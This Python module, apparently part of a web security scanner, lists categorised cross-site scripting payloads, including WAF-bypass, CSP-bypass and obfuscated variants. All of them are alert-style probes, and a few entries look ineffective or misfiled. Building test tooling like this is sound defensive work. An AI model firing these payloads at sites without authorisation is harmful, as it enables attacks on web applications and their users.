# payloads/xss.py
"""
Advanced XSS Payloads (Professional Grade)
- Covers reflected, stored, DOM-based, obfuscation, polyglots, WAF bypass, CSP bypass, and browser-specific quirks
- Modular categories for selective usage by plugins
- Designed for enterprise/MNC security teams
"""

xss_payloads = {
    "reflected": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "\"'><svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "<iframe src=javascript:alert(1)>",
        "<svg/onload=confirm(1)>",
        "<img src=x onerror=confirm(1)>",
        "<a href=# onclick=alert(1)>Click</a>",
        "<textarea oninput=alert(1)>",
        "<img src=x onmouseenter=alert(1)>",
    ],
    "stored": [
        "<script>alert('stored')</script>",
        "<img src=x onerror=alert('storedXSS')>",
        "<iframe srcdoc='<script>alert(1337)</script>'>",
        "<marquee onstart=alert('persist')>X</marquee>",
        "<video><source onerror=alert('x')>",
        "<input autofocus onfocus=alert('persisted')>",
        "<details open ontoggle=alert('stored')>",
    ],
    "dom": [
        "javascript:alert(1)",
        "#<img src=1 onerror=alert(1)>",
        "data:text/html,<script>alert(1)</script>",
        "\"/><script>document.write('DOMXSS')</script>",
        "');alert('dom');//",
        "<script>location=`javascript:alert(1)`</script>",
        "<script src=data:,alert(1)></script>",
    ],
    "scriptless": [
        "<svg><animate onbegin=alert(1)>",
        "<math><mtext></mtext><script>alert(1)</script></math>",
        "<object data=javascript:alert(1)>",
        "<svg><script xlink:href=data:,alert(1) />",
        "<iframe srcdoc=\"<img src=x onerror=alert(1)>\">",
    ],
    "obfuscation": [
        "%3Cscript%3Ealert(1)%3C/script%3E",
        "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
        "<scr<script>ipt>alert(1)</scr<script>ipt>",
        "<svg><script xlink:href=data:,alert(1) />",
        "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
        "<img src=x onerror=window>",
    ],
    "polyglot": [
        "\"'><img src=x onerror=alert(document.domain)>",
        "';alert(1);//",
        "\"/><svg/onload=confirm(1)>",
        "<iframe srcdoc='<script>alert(1)</script>'>",
        "<svg><script>alert(1)//",
        "</script><img src=x onerror=alert(1)>",
        "--><svg/onload=alert(1)>",
    ],
    "waf_bypass": [
        "<img src=x onerror=alert`1`>",
        "<scri<script>pt>alert(1)</scri</script>pt>",
        "<script/src=//0><script>alert(1)</script>",
        "<iframe src=JaVaScRiPt:alert(1)>",
        "<svg><script>top['al'+'ert']?.(1)</script></svg>",
        "<img/src=x onerror=confirm?.(1)>",
        "<script>eval('al'+'ert(1)')</script>",
        "<img src=x onerror=window >",
        "<svg><script>alert?.(1)</script></svg>",
    ],
    "protocol_smuggling": [
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">X</a>",
        "<a href=javascript:alert(1)>JS</a>",
        "<a href=vbscript:msgbox(1)>VB</a>",  # Legacy IE
    ],
    "csp_bypass": [
        "<script>location=`data:text/html,<script>alert(1)</script>`</script>",
        "<script src=\"data:,alert(1)\"></script>",
        "<iframe srcdoc='<script src=data:,alert(1)></script>'></iframe>",
    ],
    "browser_specific": [
        "<marquee onstart=alert(1)>",              # Legacy browsers
        "<isindex action=javascript:alert(1)>",    # Old HTML4 browsers
        "<keygen autofocus onfocus=alert(1)>",     # Chrome-specific
        "<video><source onerror=alert(1)>",        # Modern
        "<details open ontoggle=alert(1)>",        # Edge/Chrome
    ],
}


def get_xss_payloads(category: str = None):
    """
    Retrieve XSS payloads.
    :param category: (optional) category name (e.g., 'dom', 'waf_bypass').
    :return: list of payloads
    """
    if category and category in xss_payloads:
        return xss_payloads[category]
    # Merge everything if no category is given
    return [p for cat in xss_payloads.values() for p in cat]
